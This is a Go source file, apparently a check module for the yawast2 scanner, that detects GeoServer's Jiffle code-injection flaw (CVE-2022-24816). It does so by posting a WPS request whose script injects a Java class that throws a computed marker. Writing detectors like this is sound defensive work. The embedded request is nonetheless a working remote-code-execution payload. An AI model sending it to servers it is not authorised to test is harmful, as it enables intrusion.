package apps

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GeoServerJiffle{}) }

const ruleGeoServerJiffle = "app.geoserver.cve-2022-24816"

// geoServerJiffleExecute is a WPS Execute of ras:Jiffle whose script
// closes the comment JAI-EXT wraps it in and declares a class whose static
// block throws an exception holding %s (a marker and a product the server
// computes): the script compiles into Java, and the class initializes.
const geoServerJiffleExecute = `<?xml version="1.0" encoding="UTF-8"?>` +
	`<wps:Execute version="1.0.0" service="WPS" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" ` +
	`xmlns="http://www.opengis.net/wps/1.0.0" xmlns:wfs="http://www.opengis.net/wfs" xmlns:wps="http://www.opengis.net/wps/1.0.0" ` +
	`xmlns:ows="http://www.opengis.net/ows/1.1" xmlns:gml="http://www.opengis.net/gml" xmlns:ogc="http://www.opengis.net/ogc" ` +
	`xmlns:wcs="http://www.opengis.net/wcs/1.1.1" xmlns:xlink="http://www.w3.org/1999/xlink" ` +
	`xsi:schemaLocation="http://www.opengis.net/wps/1.0.0 http://schemas.opengis.net/wps/1.0.0/wpsAll.xsd">` +
	`<ows:Identifier>ras:Jiffle</ows:Identifier><wps:DataInputs>` +
	`<wps:Input><ows:Identifier>coverage</ows:Identifier><wps:Data><wps:ComplexData mimeType="application/arcgrid">` +
	`<![CDATA[ncols 720 nrows 360 xllcorner -180 yllcorner -90 cellsize 0.5 NODATA_value -9999  316]]></wps:ComplexData></wps:Data></wps:Input>` +
	`<wps:Input><ows:Identifier>script</ows:Identifier><wps:Data><wps:LiteralData>dest = y() - (500); // */ public class Double { ` +
	`public static double NaN = 0; static { if (true) { throw new RuntimeException(%s); } } } /**</wps:LiteralData></wps:Data></wps:Input>` +
	`<wps:Input><ows:Identifier>outputType</ows:Identifier><wps:Data><wps:LiteralData>DOUBLE</wps:LiteralData></wps:Data></wps:Input>` +
	`</wps:DataInputs><wps:ResponseForm><wps:RawDataOutput mimeType="image/tiff"><ows:Identifier>result</ows:Identifier>` +
	`</wps:RawDataOutput></wps:ResponseForm></wps:Execute>`

// GeoServerJiffle checks GeoServer for CVE-2022-24816 (JAI-EXT 1.1.21 and
// earlier; GeoServer before 2.20.4, 2.19.6 and 2.18.6, also
// CVE-2023-35042): the Jiffle map algebra script given to WPS's ras:Jiffle
// is compiled into Java with a comment it can close, so anyone who can
// reach WPS runs code on the server. Exploited in the wild.
//
// It posts the WPS Execute to /geoserver/wms (GeoServer dispatches by the
// body; the request needs no login where WPS is open, as it ships) with a
// script whose class's static block throws an exception holding a random
// marker and a product (a*b) the server computes: the product in the
// answer is the finding. Nothing else runs.
type GeoServerJiffle struct{}

func (GeoServerJiffle) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.geoserver-jiffle",
		Name: "GeoServer Jiffle code injection (CVE-2022-24816)",
		Description: "Posts GeoServer's WPS a ras:Jiffle script whose comment closes into a Java class throwing a product the server " +
			"computes: the product in the answer means anyone runs code through WPS.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "geoserver", "java", "rce"},
		Rules:         []string{ruleGeoServerJiffle},
	}
}

func (GeoServerJiffle) Run(ctx context.Context, env *engine.Env) error {
	base := "/geoserver/"
	if before, _, found := strings.Cut(env.Target.Path, "/geoserver"); found {
		base = before + "/geoserver/"
	}
	caps, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: base + "ows",
		RawQuery: "service=WPS&request=DescribeProcess&version=1.0.0&identifier=ras:Jiffle"}).String())
	if err != nil || caps.Response.StatusCode != http.StatusOK || !bytes.Contains(caps.Body, []byte("ras:Jiffle")) {
		return nil
	}
	a, b := airflowFactor(), airflowFactor()
	marker := fmt.Sprintf("yawast%d-", a+b)
	want := fmt.Sprintf("%s%d", marker, a*b)
	body := fmt.Sprintf(geoServerJiffleExecute, fmt.Sprintf(`"%s" + (%d * %d)`, marker, a, b))
	endpoint := env.Target.ResolveReference(&url.URL{Path: base + "wms"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/xml")
	ex, err := env.HTTP.Do(req)
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return nil
	}
	ev := ex.Evidence()
	ev.Payload = fmt.Sprintf(`a ras:Jiffle script closing its comment into a class whose static block throws "%s" + (%d * %d)`, marker, a, b)
	ev.Highlight = want
	ev.Data = map[string]string{"product": want, "shown": "the Jiffle script compiled into Java and its class initialized: " +
		"the exception held the product the server computed"}
	env.Emit(finding.Finding{RuleID: ruleGeoServerJiffle, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost}, Evidence: ev})
	return nil
}
